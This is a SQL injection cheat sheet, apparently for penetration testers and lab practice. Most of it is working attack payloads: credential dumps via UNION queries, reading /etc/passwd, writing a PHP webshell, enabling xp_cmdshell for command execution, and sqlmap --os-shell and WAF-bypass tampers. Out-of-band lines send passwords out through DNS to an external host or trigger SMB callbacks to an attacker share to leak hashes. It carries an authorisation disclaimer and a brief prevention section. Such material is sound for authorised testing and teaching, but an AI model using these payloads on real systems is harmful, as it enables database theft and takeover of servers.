# SQL Injection (SQLi)

SQLi is when user input reaches a SQL query unsanitised, letting you read or
change the database. This covers manual testing, sqlmap, and prevention.

**Test only apps you own or are authorised to test** — DVWA, PortSwigger labs,
your own box.

---

## Types

| Type | How you read the result |
|---|---|
| In-band / UNION | data comes back in the response |
| Error-based | data leaks in DB error messages |
| Blind boolean | page differs on true vs false |
| Blind time-based | response delays on true (`SLEEP`) |
| Out-of-band (OOB) | DB makes a DNS/HTTP callback |

## Manual detection

```sql
'                -- single quote: look for an error or changed behaviour
''               -- two quotes: error goes away? likely SQLi
' OR '1'='1      -- classic boolean true
' OR 1=1-- -     -- comment out the rest
1' AND '1'='2    -- false condition (page should change)
admin'-- -       -- auth bypass in a login form
```

## Finding the column count & reflected columns (UNION)

```sql
' ORDER BY 1-- -        -- increase until it errors -> column count
' ORDER BY 5-- -
' UNION SELECT NULL,NULL,NULL-- -          -- match the column count
' UNION SELECT 1,2,3-- -                   -- see which numbers echo back
```

## Extracting data (MySQL example)

```sql
' UNION SELECT 1,version(),database()-- -
' UNION SELECT 1,user(),@@version-- -
-- list tables
' UNION SELECT 1,table_name,3 FROM information_schema.tables WHERE table_schema=database()-- -
-- list columns
' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -
-- dump creds
' UNION SELECT 1,concat(user,0x3a,password),3 FROM users-- -
```

## Blind — boolean & time-based

```sql
-- boolean: does the page change?
' AND (SELECT SUBSTRING(version(),1,1))='8'-- -
-- time-based (MySQL)
' AND IF(1=1,SLEEP(5),0)-- -
-- time-based (MSSQL)  '; IF(1=1) WAITFOR DELAY '0:0:5'--
-- time-based (PostgreSQL)  '; SELECT CASE WHEN (1=1) THEN pg_sleep(5) ELSE pg_sleep(0) END--
```

## DBMS cheat notes

```text
MySQL:       version()  database()  information_schema  -- - or #   SLEEP(5)
MSSQL:       @@version  db_name()   WAITFOR DELAY       -- stacked queries OK
PostgreSQL:  version()  current_database()  pg_sleep()  ||  string concat
Oracle:      v$version  FROM dual   requires FROM clause
SQLite:      sqlite_version()  sqlite_master
```

## sqlmap (automation)

```bash
sqlmap -u "http://example.com/item?id=1"                    # test one param
sqlmap -u "http://example.com/item?id=1" --batch --dbs       # list databases
sqlmap -u "http://example.com/item?id=1" -D shop --tables
sqlmap -u "http://example.com/item?id=1" -D shop -T users --columns
sqlmap -u "http://example.com/item?id=1" -D shop -T users --dump
sqlmap -r request.txt --batch                                # from a saved Burp request
sqlmap -u "http://example.com/" --data "user=a&pass=b" -p user   # POST param
sqlmap -u "..." --cookie "PHPSESSID=..." --level 5 --risk 3   # deeper, authenticated
sqlmap -u "..." --dbms=mysql --technique=BEU                  # restrict DBMS/techniques
sqlmap -u "..." --os-shell                                   # OS shell if stacked+FILE priv
sqlmap -u "..." --tamper=space2comment,between               # WAF bypass tampers
sqlmap -u "..." --proxy http://127.0.0.1:8080                # through Burp
```

## WAF bypass ideas

```text
/**/  instead of spaces        '/**/OR/**/1=1-- -
case toggling                  UnIoN SeLeCt
inline comments                UNI/**/ON SEL/**/ECT
double-encode / URL-encode     %2527  %u0027
sqlmap: --tamper=charencode,space2comment,randomcase
```

---

# Advanced

## Reading & writing files

```sql
-- MySQL (needs FILE priv; secure_file_priv must allow it)
' UNION SELECT 1,LOAD_FILE('/etc/passwd'),3-- -
' UNION SELECT 1,'<?php system($_GET[0]);?>',3 INTO OUTFILE '/var/www/html/s.php'-- -
-- MSSQL
'; EXEC master..xp_dirtree '\\ATTACKER\share'--        -- also leaks NetNTLM hash (capture w/ Responder)
-- PostgreSQL
' ; COPY (SELECT '<?php system($_GET[0]);?>') TO '/var/www/html/s.php'--
```

## RCE from SQLi

```sql
-- MSSQL: enable and use xp_cmdshell
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;--
'; EXEC xp_cmdshell 'whoami';--
-- PostgreSQL: COPY ... PROGRAM (9.3+ superuser)
'; COPY cmd_exec FROM PROGRAM 'id';--
-- MySQL: UDF (lib_mysqludf_sys) if writable plugin dir, or webshell via OUTFILE above
sqlmap -u "..." --os-shell          # sqlmap automates the whole RCE path
```

## Out-of-band (OOB) exfiltration

When no output and no timing works, force the DB to make a DNS/HTTP request:

```sql
-- MSSQL DNS exfil
'; DECLARE @q varchar(99);SET @q=(SELECT TOP 1 password FROM users)+'.ID.oast.pro'; EXEC('master..xp_dirtree "\\'+@q+'\x"');--
-- Oracle
' UNION SELECT UTL_INADDR.get_host_address((SELECT user FROM dual)||'.ID.oast.pro') FROM dual--
-- MySQL (Windows, UNC)
' AND LOAD_FILE(CONCAT('\\\\',(SELECT password FROM users LIMIT 1),'.ID.oast.pro\\x'))-- -
```

## Blind optimisation

```sql
-- binary search a char instead of linear (log2 vs linear requests)
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>77-- -
-- heavy-query time trick when SLEEP is filtered (MySQL)
' AND (SELECT COUNT(*) FROM information_schema.columns A,information_schema.columns B)>0-- -
```
> sqlmap tuning: `--technique=T --time-sec=2 --threads=10 --no-cast --hex`.

## Second-order SQLi

Input is stored safely, then later used unsafely in another query (e.g. register
`admin'-- ` as a username, trigger the flaw on a profile-update query). Test by
tracking where stored values are re-queried, not just the insertion point.

## WAF bypass (tamper theory)

```text
whitespace:   '/**/OR/**/1=1   | %09 %0a %0b %0c %0d | ()
keywords:     UNI/**/ON SEL/**/ECT | UNiOn | doubled: UNIONUNION
encoding:     %2527 (double URL) | %u0027 | CHAR()/CHR() | 0xHEX | unhex()
logic:        OR 1=1  ->  OR 2>1 | AND 1  | ' OR 'a'='a
sqlmap:       --tamper=space2comment,between,randomcase,charencode,equaltolike
```

## NoSQL injection (MongoDB etc.)

```text
# auth bypass (JSON body)
{"user":"admin","pass":{"$ne":null}}
{"user":{"$gt":""},"pass":{"$gt":""}}
# in query string
username[$ne]=x&password[$ne]=x
# JS-context (where / mapReduce)
'; return true; var x='
nosqlmap          # automation
```

## Prevention (blue team)

- **Parameterised queries / prepared statements** — the real fix (never string-concatenate SQL).
- Use an **ORM** correctly; avoid raw query building with user input.
- **Least privilege** DB accounts (no `FILE`, no DBA for the web app).
- Input validation / allow-lists; a **WAF** as defence-in-depth, not the fix.
- Don't expose raw DB errors to users.

---

<div align="center">

**Author | Gresa Hisa**

</div>
